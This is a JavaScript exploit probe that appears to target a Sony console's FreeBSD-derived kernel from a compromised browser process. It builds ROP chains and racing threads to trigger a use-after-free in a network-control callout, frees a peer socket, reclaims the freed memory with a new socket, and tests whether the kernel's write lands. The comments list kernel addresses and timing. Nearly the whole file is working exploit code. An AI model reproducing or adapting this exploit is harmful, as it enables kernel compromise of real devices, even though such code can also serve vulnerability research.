// probe125 — callout (CPU 0) uses peer U; waker knote on T wakes the closer on
// a user CPU (guaranteed different CPU).  Deterministic, no scheduler luck.
//
// The netcontrol callout 0x80738a90 runs on CPU 0 (callout_init timeout_cpu;
// CPU 0 is outside the WebContent cpuset {9,11,13,14,15}).  It does:
//   0x80738a9a  or byte [T+0x12], 4        ; Sony "peer down" flag
//   0x80738ab1  r14 = [T+0x448] = U        ; CAPTURE peer
//   0x80738aea  call 0x80b2d650(T,T+0x88)  ; WALK T's knlist
//   0x80738b16  word [U+0x76] = 0xa5       ; USE peer
//
// filt_soread (0x80716727) returns 1 when [so+0x12] & 4 (0x80716747 ->
// 0x80716784).  The callout sets that bit *before* the walk, so a waker knote
// attached last on T (SLIST head) is activated at the very start of the walk.
// It wakes a closer blocked in kevent(kqW).  The closer is a user thread, so
// it can only run on CPUs 9/11/13/14/15 — never CPU 0.  The callout keeps
// walking T's 600 filler knotes, giving the closer ~60-120 us to:
//   close(U)  -> sodealloc(U) frees U on the closer's CPU
//   socket(R) -> same CPU UMA cache, LIFO -> reclaims U's chunk
//   sleep, getsockopt(R, SO_ERROR) -> 0xa5 if the callout's write landed on R.
//
// NOTE_LOWAT + high data keeps the waker knote inactive at attach time (so the
// closer does not run early); cmd24 (delay >= 0) clears T+0x12 bit 2 before
// arming, and only the callback sets it again.
//
// U and T are from different socketpairs: closing U must not wake T's knlist,
// or close(U) would block on T+0xf0 (held by the callout's walk).
const P125_FILL = 460;
const P125_DELAY_US = 30000;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mb = (n) => malloc(n);
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const ts = (ms) => {
    const p = m(16);
    write64(p, 0);
    write64(p + 8, ms * 1000000);
    return p;
  };

  const sv = m(16);            // pair A: sv[0]=U (peer, freed), sv[1]=U_peer
  const tv = m(16);            // pair B: tv[0]=T (owner, knotes), tv[1]=T_peer
  const linkbuf = m(16);       // {fd0=U, fd1=T, delay_us}
  const ch = m(0x20);          // struct kevent change
  write16(ch + 8, -1);         // EVFILT_READ
  write16(ch + 10, 1);         // EV_ADD
  write32(ch + 12, 1);         // fflags = NOTE_LOWAT
  write64(ch + 16, 0x100000);  // data  = high -> inactive until peer-down bit
  const scratch = m(8);
  const kqW = m(8);
  const rSlot = m(8);
  const evbuf = m(0x40);
  const val = m(4);
  const len = m(4);
  write32(len, 4);
  const kret = m(8);
  const tArm = m(16);
  const tAttach = m(16);
  const tWake = m(16);
  const tSock = m(16);
  const high = m(4);
  write32(high, 0x100000);
  const ts30 = ts(30);
  const ts60 = ts(60);
  const ts90 = ts(90);
  const ts5 = ts(5);
  const rl = m(16);
  write64(rl, 4096);
  write64(rl + 8, 4096);

  // ---------- filler thread: P125_FILL EVFILT_READ knotes on T=tv[1] ----------
  const st0 = mb(0x800 + P125_FILL * 10 * 8 + 0x100);
  const H0 = st0 + 0x800;
  const w0 = [];
  w0.push(t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, ch, STORE_EDI);
  w0.push(t.pop_rsi, ch, t.pop_rdx, 1, t.pop_r8, 0, t.pop_r9, 0);
  for (let i = 0; i < P125_FILL; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rcx, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);

  // ---------- closer thread ----------
  const stC = mb(0x2000);
  const HC = stC + 0x1000;
  const wC = [];
  // block on kqW (60 ms timeout)
  wC.push(
    t.pop_rax, 363,
    t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, ts60,
    WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  // clock
  wC.push(
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  // close(U = sv[0])
  wC.push(
    t.pop_rax, 6, t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  // R = socket(AF_UNIX, SOCK_STREAM, 0)
  wC.push(
    t.pop_rax, 97,
    t.pop_rdi, 1, t.pop_rsi, 1, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, rSlot, t.store_rax,
  );
  // clock after socket(R)
  wC.push(
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tSock,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  // let the callout walk reach the peer write
  wC.push(
    t.pop_rax, 240, t.pop_rdi, ts5,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  // getsockopt(R, SOL_SOCKET, SO_ERROR, &val, &len)
  wC.push(
    t.pop_rax, 118, t.pop_rdi, rSlot, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1007,
    t.pop_rcx, val, t.pop_r8, len, t.pop_r9, 0, WRAP,
  );
  wC.push(t.pop_rdi, 0, THR_EXIT);
  emit(HC, wC);

  // ---------- main ----------
  write32(linkbuf + 8, P125_DELAY_US);
  const calls = [];
  const raw = (w, tag) => calls.push({ raw: w, tag });
  const sleep = (p, tag) => raw([
    t.pop_rax, 240, t.pop_rdi, p,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag);

  raw([t.pop_rax, 195, t.pop_rdi, 8, t.pop_rsi, rl,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'rlimit');

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'spU' });
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, tv], tag: 'spT' });
  // SO_RCVLOWAT high on T: filt_soread's sb_cc>=sb_lowat branch stays false, so
  // the waker knote cannot be born active even if NOTE_LOWAT were ignored.
  raw([t.pop_rax, 105, t.pop_rdi, tv + 4, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1004, t.pop_rcx, high, t.pop_r8, 4,
    t.pop_r9, 0, WRAP], 'lowat');

  // Reserve the waker kqueue BEFORE the fillers: the fd table is ~512 strong
  // and the 460 filler kqueues must not starve it.
  raw([KQUEUE, t.pop_rdi, kqW, t.store_rax], 'kqw');

  calls.push({ address: THR, args: [mkThread(st0, 0x800), 0x68], tag: 'thr_fill' });
  sleep(ts30, 'fill'); // a few ms for the attaches

  // linkbuf = {fd0=U, fd1=T, delay_us}; this both links and arms the callout.
  raw([t.pop_rdi, sv, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], 'lbU');
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], 'lbT');
  raw([t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf,
    t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'linkarm');
  calls.push({ rax: 232, address: WRAP, args: [4, tArm, 0, 0, 0, 0], tag: 'tarm' });

  // waker knote LAST on T -> SLIST head; inactive until the callout sets +0x12.
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, ch, STORE_EDI], 'wid');
  raw([t.pop_rdi, kqW, MOV_EDI, t.pop_rsi, ch,
    t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, KEVENT], 'wake_add');
  calls.push({ rax: 232, address: WRAP, args: [4, tAttach, 0, 0, 0, 0], tag: 'tattach' });

  calls.push({ address: THR, args: [mkThread(stC, 0x1000), 0x68], tag: 'thr_close' });
  sleep(ts90, 'tail');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
    { tag: 'arm', addr: tArm, length: 16 },
    { tag: 'attach', addr: tAttach, length: 16 },
    { tag: 'wake', addr: tWake, length: 16 },
    { tag: 'sock', addr: tSock, length: 16 },
    { tag: 'sv', addr: sv, length: 8 },
    { tag: 'tv', addr: tv, length: 8 },
  ];
  return calls;
}
